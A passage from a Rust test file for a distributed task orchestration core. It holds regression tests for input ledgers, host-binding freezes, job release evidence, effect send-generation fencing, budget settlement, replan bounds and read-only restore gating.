    //    AND can be resolved via ResolveUncertainInput without an Attempt!
    let mut legacy = HomeState::default();
    let ws = Workspace {
        id: WS.into(),
        home_id: "h1".into(),
        epoch: (1 << 32) | 1,
        mode: HomeMode::Active,
        policy_generation: 1,
        budget_total: 100,
        budget_reserved: 0,
        budget_spent: 0,
        next_queue_no: 2,
        next_approval_no: 1,
        limits: Limits::default(),
    };
    let init = legacy
        .decide(&Input::Init { workspace: Box::new(ws), devices: vec![dev("op", &all_roles())] }, h.now);
    apply(&mut legacy, &init);
    let mut t_leg = wovra_core::home::Task {
        id: "t-leg".into(),
        rev: 2,
        barrier: 1,
        state: TaskState::Reconciling,
        reason: String::new(),
        session: SESSION.into(),
        creator: "op".into(),
        submit_command: "c0".into(),
        input: String::new(),
        base: "b0".into(),
        needs: vec![],
        pinned_runner: None,
        retry_safe: false,
        reserved: 0,
        fence: 1,
        active_attempt: None,
        last_attempt: None,
        unproven: BTreeSet::new(),
        auto_retries: 0,
        cancel_requested: false,
        pause_requested: false,
        needs_review: false,
        checkpoint: String::new(),
        manifest: String::new(),
        queue_no: 1,
        next_input: 2,
        inputs_read: 1,
    };
    t_leg.inputs_read = 1;
    legacy.apply(&wovra_core::home::Change::Task(t_leg));
    legacy.apply(&wovra_core::home::Change::Input(wovra_core::home::InputItem {
        task: "t-leg".into(),
        no: 1,
        command_id: "f1".into(),
        text: "legacy input".into(),
        logical_input_id: "li-legacy-1".into(),
        tracked_by_ledger: false,
    }));
    let led = legacy.input_ledger("t-leg");
    assert_eq!(led.len(), 1);
    assert_eq!(led[0].state, InputDeliveryState::Uncertain);
    assert!(led[0].attempt.is_none());
    assert_eq!(led[0].delivery_no, 0);

    let d_res = legacy.decide(
        &Input::ResolveUncertainInput {
            from: Harness::id("op"),
            command_id: "res-leg-1".into(),
            resolution: ResolveUncertainInput {
                task: "t-leg".into(),
                logical_input_id: "li-legacy-1".into(),
                expected_delivery_no: 0,
                choice: InputResolution::MarkUserSkipped,
            },
        },
        h.now,
    );
    assert!(d_res.refused.is_none(), "{d_res:?}");
    apply(&mut legacy, &d_res);
    assert_eq!(legacy.input_ledger("t-leg")[0].state, InputDeliveryState::UserSkipped);
}

#[test]
fn astra_p0_9_frozen_host_id_survives_rebind_and_retains_full_upstream_host_set() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "host-alpha", false, true);
    h.bind_host("r2", "host-beta", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "p09-t".into(),
        spec: Box::new(standalone_spec("t-p09", "src/h9.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-p09");
    let exec_dev = h.state.attempts[&a1.attempt].runner.clone();
    let orig_host = h.state.attempts[&a1.attempt].host_id.clone();
    assert!(!orig_host.is_empty());
    assert_eq!(h.state.attempts[&a1.attempt].host_binding_gen, 1);

    // Complete & stop, then REBIND `exec_dev` to a brand-new host_id `host-spoof`!
    h.complete_and_stop(&a1, "man-p09", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-p09"))
        .unwrap()
        .clone();
    assert!(vj.upstream_hosts.contains(&orig_host));
    assert_ne!(vj.verifier_host, orig_host);
    // Rebind exec_dev AFTER execution finished: frozen Attempt.host_id MUST NOT change!
    h.apply_input(Input::BindHost(HostBinding {
        device: exec_dev,
        host_id: "host-spoof".into(),
        binding_gen: 2,
        is_mac: false,
        can_verify: true,
        history_access: true,
    }));
    assert_eq!(h.state.attempts[&a1.attempt].host_id, orig_host);
    // Even on BuildCandidate after NodeVerify passes, upstream_hosts MUST still contain `orig_host`!
    h.pass_job(&vj.assignment_id, None);
    let bj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::BuildCandidate && j.task.as_deref() == Some("t-p09"))
        .unwrap();
    assert!(bj.upstream_hosts.contains(&orig_host));
}

#[test]
fn astra_p0_10_contradictory_release_never_started_rejected_after_report() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 1);
    h.heartbeat("r2", &[], 1);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "p10-t".into(),
        spec: Box::new(standalone_spec("t-p10", "src/p10.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-p10");
    h.complete_and_stop(&a1, "man-p10", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-p10"))
        .unwrap()
        .clone();
    let v_from = Harness::id(&vj.verifier_device);
    h.apply_input(Input::Job {
        from: v_from.clone(),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    // Report a failed run with Indeterminate evidence -> StopPending!
    let d_rep = h.apply_input(Input::Job {
        from: v_from.clone(),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: false,
                exit_code: 1,
                result_digest: sha256(b"fail"),
                log_object_sha256: sha256(b"fail-log"),
                result_commit: String::new(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 0,
            }),
            evidence: ProcessEvidence::Indeterminate,
        },
    });
    assert!(d_rep.refused.is_none());
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::StopPending);

    // Contradictory Release(NeverStarted) MUST be rejected and keep StopPending + slot occupied!
    let d_contra = h.apply_input(Input::Job {
        from: v_from.clone(),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Release { evidence: ProcessEvidence::NeverStarted },
    });
    assert_eq!(d_contra.refused.as_ref().map(|r| r.code), Some(ErrorCode::VersionConflict));
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::StopPending);
    assert!(h.state.unified.jobs[&vj.assignment_id].occupies_slot());

    // Verified Release(Stopped) settles it cleanly!
    let d_ok = h.apply_input(Input::Job {
        from: v_from,
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Release { evidence: ProcessEvidence::Stopped },
    });
    assert!(d_ok.refused.is_none());
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::Settled);
    assert!(!h.state.unified.jobs[&vj.assignment_id].occupies_slot());
}

#[test]
fn astra_p1_11_v1_effect_fenced_by_send_gen_and_rejects_legacy_publish() {
    let mut h = Harness::new(vec![dev("op", &all_roles()), dev("r1", &[Role::Read, Role::Execute])]);
    h.state.unified_enabled = false;
    h.heartbeat("r1", &[], 2);
    h.cmd(
        "op",
        Kind::Submit(v1::Submit {
            task: "t-v1".into(),
            session: SESSION.into(),
            text: String::new(),
            input: "work".into(),
            base: "b1".into(),
            needs: vec![],
            pinned_runner: String::new(),
            budget_units: 10,
            retry_safe: false,
        }),
    );
    let a1 = h.start_active_attempt("t-v1");

    // 1. Legacy v1 git-push / publish MUST be rejected!
    let d_pub = h.msg(
        "r1",
        Body::EffectRequest(v1::EffectRequest {
            r#ref: Some(a1.clone()),
            action_id: "t-v1/push".into(),
            kind: "git-push".into(),
            target: "origin/main".into(),
            expected_old: "abc".into(),
            params_digest: sha256(b"d").to_vec(),
            checkpoint: "cp".into(),
            last_chunk: 0,
        }),
    );
    assert_eq!(error_of(&d_pub), Some(ErrorCode::PermissionDenied));

    // 2. Send generation fencing: stale send_gen=1 callback MUST NOT settle send_gen=2!
    let req_msg = |lref: &v1::LeaseRef| {
        Body::EffectRequest(v1::EffectRequest {
            r#ref: Some(lref.clone()),
            action_id: "t-v1/hook".into(),
            kind: "webhook-post".into(),
            target: "https://api.example.com/hook".into(),
            expected_old: "abc".into(),
            params_digest: sha256(b"d").to_vec(),
            checkpoint: "cp".into(),
            last_chunk: 0,
        })
    };
    h.msg("r1", req_msg(&a1));
    h.report_stopped(&a1);
    // Approve gen 1
    let ap1 = h.state.approvals.values().next().unwrap().clone();
    h.cmd(
        "op",
        Kind::Decide(v1::Decide {
            approval: ap1.id,
            action_id: "t-v1/hook".into(),
            params_digest: sha256(b"d").to_vec(),
            policy_generation: ap1.policy_generation,
            verdict: Verdict::Approve as i32,
        }),
    );
    let a2 = h.start_active_attempt("t-v1");
    let d_send1 = h.msg("r1", req_msg(&a2));
    assert_eq!(d_send1.actions, [Action::CallRemote { action_id: "t-v1/hook".into(), send_gen: 1 }]);
    // NoResponse -> Unknown -> ProvenAbsent -> re-approved -> send_gen = 2!
    h.apply_input(Input::Remote {
        action_id: "t-v1/hook".into(),
        send_gen: 1,
        outcome: RemoteOutcome::NoResponse,
    });
    h.apply_input(Input::Probe {
        action_id: "t-v1/hook".into(),
        send_gen: 1,
        outcome: ProbeOutcome::ProvenAbsent,
    });
    h.report_stopped(&a2);
    let ap2 = h.state.approvals.values().find(|a| a.state == ApprovalState::Pending).unwrap().clone();
    h.cmd(
        "op",
        Kind::Decide(v1::Decide {
            approval: ap2.id,
            action_id: "t-v1/hook".into(),
            params_digest: sha256(b"d").to_vec(),
            policy_generation: ap2.policy_generation,
            verdict: Verdict::Approve as i32,
        }),
    );
    let a3 = h.start_active_attempt("t-v1");
    let d_send2 = h.msg("r1", req_msg(&a3));
    assert_eq!(d_send2.actions, [Action::CallRemote { action_id: "t-v1/hook".into(), send_gen: 2 }]);
    // Stale send_gen = 1 Done callback MUST be ignored!
    h.apply_input(Input::Remote {
        action_id: "t-v1/hook".into(),
        send_gen: 1,
        outcome: RemoteOutcome::Done { receipt: "stale-gen-1".into() },
    });
    assert_eq!(h.state.effects["t-v1/hook"].state, EffectState::Sending);
    // Matching send_gen = 2 settles it!
    h.apply_input(Input::Remote {
        action_id: "t-v1/hook".into(),
        send_gen: 2,
        outcome: RemoteOutcome::Done { receipt: "fresh-gen-2".into() },
    });
    assert_eq!(h.state.effects["t-v1/hook"].state, EffectState::Done);
    assert_eq!(h.state.effects["t-v1/hook"].receipt, "fresh-gen-2");
}

#[test]
fn astra_p1_12_internal_job_cost_reserved_and_settled_under_parent_budget() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.verify_job_budget_units = 5;
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // Budget 20: attempt uses 4 -> 16 free -> NodeVerify reserves 5 -> settles 3!
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "p12-t".into(),
        spec: Box::new(standalone_spec("t-p12", "src/p12.rs", 20, false)),
    });
    let parent_id = h.state.unified.tasks["t-p12"].parent_budget.clone();
    let a1 = h.start_active_attempt("t-p12");
    h.complete_and_stop(&a1, "man-p12", 4);

    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-p12"))
        .unwrap()
        .clone();
    assert_eq!(vj.state, JobState::Assigned);
    assert_eq!(vj.budget_units, 5);
    assert_eq!(h.state.unified.budget.allowances[&vj.assignment_id].granted, 5);
    assert_eq!(h.state.unified.budget.parents[&parent_id].reserved, 5);

    // Settle NodeVerify with cost_units = 3 (returning 2 unused units to parent!)
    let v_from = Harness::id(&vj.verifier_device);
    h.apply_input(Input::Job {
        from: v_from.clone(),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    h.apply_input(Input::Job {
        from: v_from,
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"ok"),
                log_object_sha256: sha256(b"log"),
                result_commit: "commit-man-p12".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 3,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert_eq!(h.state.unified.budget.allowances[&vj.assignment_id].used, 3);
    assert_eq!(h.state.unified.budget.parents[&parent_id].spent, 7);
}

#[test]
fn astra_p1_13_durable_lead_bounds_and_replan_convergence() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    let mut pol = default_policy(&["r1", "r2"]);
    pol.lead_bounds = LeadBounds {
        max_replans: 1,
        max_clarifications: 1,
        max_subagents: 2,
        max_tool_calls: 2,
        max_duration_ms: 60_000,
        max_auto_retries: 1,
    };
    h.configure_policy_and_repo(pol, "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // 1. TriggerReplan: blind empty-reason replan rejected; explicit replan #1 succeeds; replan #2 hits max_replans!
    let p = plan(vec![node_spec("a", &[], &["src/a.rs"], "cargo test", 10, &[])], 20, "cargo test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-conv".into(),
            session: SESSION.into(),
            plan: Some(p.clone()),
        }),
    );
    // LeadReplan proposing the EXACT same plan digest is rejected for convergence!
    h.apply_input(Input::StartLeadTurn {
        from: Harness::id("op"),
        command_id: "lead-replan-same".into(),
        turn: Box::new(LeadTurn {
            task: "t-lrep".into(),
            turn_id: "turn-r1".into(),
            session: SESSION.into(),
            buddy_id: "buddy-rep".into(),
            replan: true,
            input: "replan".into(),
            base: "base-sha-0".into(),
            needs: vec![],
            read_paths: vec![],
            engine: "codex".into(),
            model: "m1".into(),
            command_units: 50,
            turn_units: 10,
        }),
    });
    let lr = h.start_active_attempt("t-lrep");
    let lr_runner = h.state.attempts[&lr.attempt].runner.clone();
    let lr_rev = h.state.tasks["t-lrep"].rev;
    let same_payload = freeze_lead_outcome(&v1::LeadOutcome {
        outcome: Some(lead_outcome::Outcome::ProposeGraph(v1::ProposeGraph {
            graph_id: "g-conv".into(),
            plan: Some(p),
        })),
    })
    .unwrap();
    let d_dup_plan = h.msg(
        &lr_runner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lr),
                turn_id: "turn-r1".into(),
                task_rev: lr_rev,
            }),
            payload: same_payload,
        }),
    );
    assert_eq!(error_of(&d_dup_plan), Some(ErrorCode::VersionConflict));

    // Replan #1 with explicit reason succeeds
    let rev1 = h.state.unified.graphs["g-conv"].rev;
    let d_r1 = h.cmd(
        "op",
        Kind::TriggerReplan(v1::TriggerReplan {
            graph_id: "g-conv".into(),
            graph_version: 1,
            expected_rev: rev1,
            reason: "retry with fresh plan".into(),
        }),
    );
    assert!(error_of(&d_r1).is_none());
    assert_eq!(h.state.unified.graphs["g-conv"].version, 2);

    // Replan #2 exceeds max_replans = 1 -> rejected with BudgetExceeded!
    let rev2 = h.state.unified.graphs["g-conv"].rev;
    let d_r2 = h.cmd(
        "op",
        Kind::TriggerReplan(v1::TriggerReplan {
            graph_id: "g-conv".into(),
            graph_version: 2,
            expected_rev: rev2,
            reason: "another replan".into(),
        }),
    );
    assert_eq!(error_of(&d_r2), Some(ErrorCode::BudgetExceeded));

    // 2. Durable tool call bound enforced!
    let tid = h.state.unified.nodes_of("g-conv", 2)["a"].task.clone().unwrap();
    let a1 = h.start_active_attempt(&tid);
    let d_tc1 = h.apply_input(Input::RecordToolCall { attempt: a1.attempt.clone(), count: 2 });
    assert!(d_tc1.refused.is_none());
    let d_tc2 = h.apply_input(Input::RecordToolCall { attempt: a1.attempt.clone(), count: 1 });
    assert_eq!(d_tc2.refused.as_ref().map(|r| r.code), Some(ErrorCode::BudgetExceeded));

    // 3. Duration bound enforced on LeadOutcome!
    h.apply_input(Input::StartLeadTurn {
        from: Harness::id("op"),
        command_id: "lead-dur".into(),
        turn: Box::new(LeadTurn {
            task: "t-ldur".into(),
            turn_id: "turn-d1".into(),
            session: SESSION.into(),
            buddy_id: "buddy-dur".into(),
            replan: false,
            input: "plan".into(),
            base: "base-sha-0".into(),
            needs: vec![],
            read_paths: vec![],
            engine: "codex".into(),
            model: "m1".into(),
            command_units: 50,
            turn_units: 10,
        }),
    });
    let lref = h.start_active_attempt("t-ldur");
    let lrunner = h.state.attempts[&lref.attempt].runner.clone();
    // Advance past max_duration_ms (60_000) while renewing lease
    h.advance_ms(30_000);
    h.msg(&lrunner, Body::Renew(v1::Renew { r#ref: Some(lref.clone()), echo: 10 }));
    h.advance_ms(35_000);
    let lrev = h.state.tasks["t-ldur"].rev;
    let payload = freeze_lead_outcome(&v1::LeadOutcome {
        outcome: Some(lead_outcome::Outcome::AskUser(v1::AskUser {
            question: "too late?".into(),
            options: vec![],
        })),
    })
    .unwrap();
    let d_late = h.msg(
        &lrunner,
        Body::LeadOutcomeReport(v1::LeadOutcomeReport {
            binding: Some(v1::LeadOutcomeBinding {
                r#ref: Some(lref),
                turn_id: "turn-d1".into(),
                task_rev: lrev,
            }),
            payload,
        }),
    );
    assert_eq!(error_of(&d_late), Some(ErrorCode::BudgetExceeded));
}

// ============================================================================
// 8. Astra Round-2 Compliance Regression Tests (9 P0 + 1 P1)
// ============================================================================

#[test]
fn astra_r2_p0_1_receipt_lookup_and_replay_gated_behind_active_mode() {
    let mut h = Harness::new(vec![dev("op", &all_roles()), dev("r1", &[Role::Read, Role::Execute])]);
    h.configure_policy_and_repo(default_policy(&["r1"]), "r1");
    h.bind_host("r1", "h1", false, true);
    h.heartbeat("r1", &[], 2);

    // 1. Create receipts via all three command paths while HomeMode::Active:
    //    (a) Body::Command
    let cmd_frame = freeze_command(
        "r2-cmd-1",
        Kind::Submit(v1::Submit {
            task: "t-leg-1".into(),
            session: SESSION.into(),
            text: "hi".into(),
            input: "i1".into(),
            base: "b0".into(),
            needs: vec![],
            pinned_runner: String::new(),
            retry_safe: false,
            budget_units: 1,
        }),
    )
    .unwrap();
    let d_cmd = h.msg("op", Body::Command(cmd_frame.clone()));
    assert!(error_of(&d_cmd).is_none());

    //    (b) Input::SubmitEnriched
    let enr_sub = v1::Submit {
        task: "t-enr-1".into(),
        session: SESSION.into(),
        text: "enr".into(),
        input: "i2".into(),
        base: "b0".into(),
        needs: vec![],
        pinned_runner: String::new(),
        retry_safe: false,
        budget_units: 1,
    };
    let enr_digest = sha256(b"enr-orig");
    let d_enr = h.apply_input(Input::SubmitEnriched {
        from: Harness::id("op"),
        command_id: "r2-enr-1".into(),
        original_digest: enr_digest,
        submit: Box::new(enr_sub.clone()),
    });
    assert!(error_of(&d_enr).is_none());

    //    (c) local_input via Input::SubmitTask
    let spec = standalone_spec("t-loc-1", "src/loc.rs", 10, false);
    let d_loc = h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-loc-1".into(),
        spec: Box::new(spec.clone()),
    });
    assert!(d_loc.refused.is_none());

    // 2. Restore Home -> RestoredReadOnly. EVERY receipt replay AND digest-mismatch probe MUST
    //    return HomeReadOnly (never Accepted(duplicate=true) or IdReused)!
    let old_home = h.state.ws().home_id.clone();
    let old_epoch = h.state.ws().epoch;
    h.apply_input(Input::RestoredAs { home_id: "h-restored".into(), restore_instance_id: "ri-r2-1".into() });
    assert_eq!(h.state.ws().mode, HomeMode::RestoredReadOnly);

    let cmd_frame_diff = freeze_command(
        "r2-cmd-1",
        Kind::Submit(v1::Submit {
            task: "t-other".into(),
            session: SESSION.into(),
            text: "diff".into(),
            input: "i9".into(),
            base: "b0".into(),
            needs: vec![],
            pinned_runner: String::new(),
            retry_safe: false,
            budget_units: 1,
        }),
    )
    .unwrap();
    let spec_diff = standalone_spec("t-loc-diff", "src/diff.rs", 10, false);

    for stage in ["read-only", "isolated"] {
        if stage == "isolated" {
            let d_iso = h.apply_input(Input::RecordIsolationProof(IsolationProof {
                restore_instance_id: "ri-r2-1".into(),
                old_home_id: old_home.clone(),
                old_home_epoch: old_epoch,
                evidence: "signed-receipt".into(),
            }));
            assert!(d_iso.refused.is_none());
            assert_eq!(h.state.ws().mode, HomeMode::RestoredReadOnly);
        }
        assert_eq!(error_of(&h.msg("op", Body::Command(cmd_frame.clone()))), Some(ErrorCode::HomeReadOnly));
        assert_eq!(
            error_of(&h.msg("op", Body::Command(cmd_frame_diff.clone()))),
            Some(ErrorCode::HomeReadOnly)
        );
        assert_eq!(
            error_of(&h.apply_input(Input::SubmitEnriched {
                from: Harness::id("op"),
                command_id: "r2-enr-1".into(),
                original_digest: enr_digest,
                submit: Box::new(enr_sub.clone()),
            })),
            Some(ErrorCode::HomeReadOnly)
        );
        assert_eq!(
            error_of(&h.apply_input(Input::SubmitEnriched {
                from: Harness::id("op"),
                command_id: "r2-enr-1".into(),
                original_digest: sha256(b"different"),
                submit: Box::new(enr_sub.clone()),
            })),
            Some(ErrorCode::HomeReadOnly)
        );
        assert_eq!(
            h.apply_input(Input::SubmitTask {
                from: Harness::id("op"),
                command_id: "r2-loc-1".into(),
                spec: Box::new(spec.clone()),
            })
            .refused
            .as_ref()
            .map(|r| r.code),
            Some(ErrorCode::HomeReadOnly)
        );
        assert_eq!(
            h.apply_input(Input::SubmitTask {
                from: Harness::id("op"),
                command_id: "r2-loc-1".into(),
                spec: Box::new(spec_diff.clone()),
            })
            .refused
            .as_ref()
            .map(|r| r.code),
            Some(ErrorCode::HomeReadOnly)
        );
    }
}

#[test]
fn astra_r2_p0_2_digest_only_wire_effect_and_zero_durable_call_seq_refused() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);

    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-2-sub".into(),
        spec: Box::new(standalone_spec("t-r2-2", "src/e2.rs", 20, false)),
    });
    let a1 = h.start_active_attempt("t-r2-2");
    let runner = h.state.attempts[&a1.attempt].runner.clone();

    // 1. Digest-only wire Body::EffectRequestV2 MUST be refused with InvalidMessage!
    let d_wire = h.msg(
        &runner,
        Body::EffectRequestV2(v1::EffectRequestV2 {
            r#ref: Some(a1.clone()),
            action_id: "caller-supplied".into(),
            kind: EffectKindV2::ExternalRemote as i32,
            target: "https://api.example.com/v2".into(),
            expected_old: String::new(),
            params_digest: sha256(b"opaque-digest-only").to_vec(),
            checkpoint: "cp1".into(),
            last_chunk: 0,
            verification_trust: VerificationTrust::IndependentVerified as i32,
            ..Default::default()
        }),
    );
    assert_eq!(error_of(&d_wire), Some(ErrorCode::InvalidMessage));
    assert!(h.state.unified.effects.is_empty());

    // 2. RequestEffectV2 with durable_call_seq == 0 MUST be refused!
    let d_zero = h.apply_input(Input::RequestEffectV2 {
        from: Harness::id(&runner),
        lease: a1.clone(),
        request: CanonicalEffectRequest {
            kind: EffectKind::ExternalRemote,
            target: "https://api.example.com/v2".into(),
            expected_old: String::new(),
            canonical_payload: br#"{"k":"v"}"#.to_vec(),
            origin_call_id: "call-1".into(),
            durable_call_seq: 0,
        },
        checkpoint: "cp1".into(),
        last_chunk: 0,
        verification_trust: VerificationTrust::IndependentVerified,
    });
    assert_eq!(d_zero.refused.as_ref().map(|r| r.code), Some(ErrorCode::InvalidMessage));

    // 3. RequestEffectV2 with empty canonical_payload MUST be refused!
    let d_empty = h.apply_input(Input::RequestEffectV2 {
        from: Harness::id(&runner),
        lease: a1.clone(),
        request: CanonicalEffectRequest {
            kind: EffectKind::ExternalRemote,
            target: "https://api.example.com/v2".into(),
            expected_old: String::new(),
            canonical_payload: vec![],
            origin_call_id: "call-1".into(),
            durable_call_seq: 1,
        },
        checkpoint: "cp1".into(),
        last_chunk: 0,
        verification_trust: VerificationTrust::IndependentVerified,
    });
    assert_eq!(d_empty.refused.as_ref().map(|r| r.code), Some(ErrorCode::InvalidMessage));

    // 4. Typed canonical payload with non-zero durable_call_seq succeeds and computes digest in Home!
    let req = CanonicalEffectRequest {
        kind: EffectKind::ExternalRemote,
        target: "https://api.example.com/v2".into(),
        expected_old: String::new(),
        canonical_payload: br#"{"action":"deploy","id":42}"#.to_vec(),
        origin_call_id: "call-1".into(),
        durable_call_seq: 1,
    };
    let d_ok = h.apply_input(Input::RequestEffectV2 {
        from: Harness::id(&runner),
        lease: a1,
        request: req.clone(),
        checkpoint: "cp1".into(),
        last_chunk: 0,
        verification_trust: VerificationTrust::IndependentVerified,
    });
    assert!(d_ok.refused.is_none());
    let eff = h.state.unified.effects.values().next().unwrap();
    assert_eq!(eff.canonical_request.as_ref(), Some(&req));
    assert_eq!(eff.params_digest, req.canonical_params_digest());
    assert_eq!(eff.intent_key, req.intent_key(&EffectSubject::Task("t-r2-2".into())));
}

#[test]
fn astra_r2_p0_3_verify_template_revalidated_at_dispatch_claim_and_report() {
    let mut h = Harness::new(vec![
        dev("op", &all_roles()),
        dev("r1", &[Role::Read, Role::Execute]),
        dev("r2", &[Role::Read, Role::Execute]),
    ]);
    h.configure_policy_and_repo(default_policy(&["r1", "r2"]), "r2");
    h.bind_host("r1", "h1", false, true);
    h.bind_host("r2", "h2", false, true);
    h.heartbeat("r1", &[], 2);
    h.heartbeat("r2", &[], 2);

    // Part A: Dispatch revalidation — remove template before NodeVerify can be assigned!
    let p = plan(vec![node_spec("a", &[], &["src/a.rs"], "cargo-test", 20, &[])], 20, "cargo-test");
    h.cmd(
        "op",
        Kind::CreateGraph(v1::CreateGraph {
            graph_id: "g-r2-3".into(),
            session: SESSION.into(),
            plan: Some(p),
        }),
    );
    let tid = h.state.unified.nodes_of("g-r2-3", 1)["a"].task.clone().unwrap();
    let a1 = h.start_active_attempt(&tid);
    // Take the other runner offline by advancing past runner_online_ms while keeping exec_runner renewed
    let exec_runner = h.state.attempts[&a1.attempt].runner.clone();
    let other_runner = if exec_runner == "r1" { "r2" } else { "r1" };
    h.advance_ms(h.state.ws().limits.lease_ttl_ms / 2);
    h.msg(&exec_runner, Body::Renew(v1::Renew { r#ref: Some(a1.clone()), echo: 1 }));
    h.heartbeat(&exec_runner, &[], 2);
    h.advance_ms(h.state.ws().limits.heartbeat_timeout_ms + 1);
    h.heartbeat(&exec_runner, &[], 2);
    h.complete_and_stop(&a1, "man-r2-3", 2);
    // NodeVerify is now Queued (waiting for other_runner to come online).
    let qj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some(&tid))
        .unwrap()
        .clone();
    assert_eq!(qj.state, JobState::Queued);

    // Mutate workspace policy to REMOVE "cargo-test" template, then bring other_runner online!
    let mut stripped = default_policy(&["r1", "r2"]);
    stripped.verify_templates.remove("cargo-test");
    h.apply_input(Input::SetPolicy(Box::new(stripped)));
    h.heartbeat(other_runner, &[], 2);

    // Queued NodeVerify MUST NOT be assigned (no fallback to raw plan text!), graph pauses cleanly,
    // and the unneeded queued job is cleanly released!
    assert_eq!(h.state.unified.jobs[&qj.assignment_id].state, JobState::Released);
    assert!(h.state.unified.jobs[&qj.assignment_id].verifier_device.is_empty());
    assert_eq!(h.state.unified.graphs["g-r2-3"].status, GraphStatusProto::Paused);

    // Part B: Claim & Report revalidation on standalone task when template is mutated via SetPolicy!
    h.apply_input(Input::SetPolicy(Box::new(default_policy(&["r1", "r2"]))));
    h.apply_input(Input::SubmitTask {
        from: Harness::id("op"),
        command_id: "r2-3-t".into(),
        spec: Box::new(standalone_spec("t-r2-3", "src/v3.rs", 20, false)),
    });
    let sa = h.start_active_attempt("t-r2-3");
    h.complete_and_stop(&sa, "man-s3", 2);
    let vj = h
        .state
        .unified
        .jobs
        .values()
        .find(|j| j.kind == JobKind::NodeVerify && j.task.as_deref() == Some("t-r2-3"))
        .unwrap()
        .clone();
    assert_eq!(vj.state, JobState::Assigned);

    // Claim succeeds while template is valid
    let d_claim = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Claim,
    });
    assert!(d_claim.refused.is_none());

    // Mutate "cargo-test" command via SetPolicy -> seals in-flight job AND rejects Report with StaleLease!
    let mut mutated = default_policy(&["r1", "r2"]);
    mutated.verify_templates.get_mut("cargo-test").unwrap().command = "cargo test --locked".into();
    h.apply_input(Input::SetPolicy(Box::new(mutated)));
    assert_eq!(h.state.unified.jobs[&vj.assignment_id].state, JobState::StopPending);

    let d_rep = h.apply_input(Input::Job {
        from: Harness::id(&vj.verifier_device),
        assignment_id: vj.assignment_id.clone(),
        job_gen: vj.job_gen,
        message: JobMessage::Report {
            result: Box::new(JobResult {
                passed: true,
                exit_code: 0,
                result_digest: sha256(b"r"),
                log_object_sha256: sha256(b"l"),
                result_commit: "sha-s3".into(),
                composed_bundle_sha256: [0; 32],
                candidate: None,
                cost_units: 0,
            }),
            evidence: ProcessEvidence::Stopped,
        },
    });
    assert_eq!(d_rep.refused.as_ref().map(|r| r.code), Some(ErrorCode::StaleLease));
}

#[test]
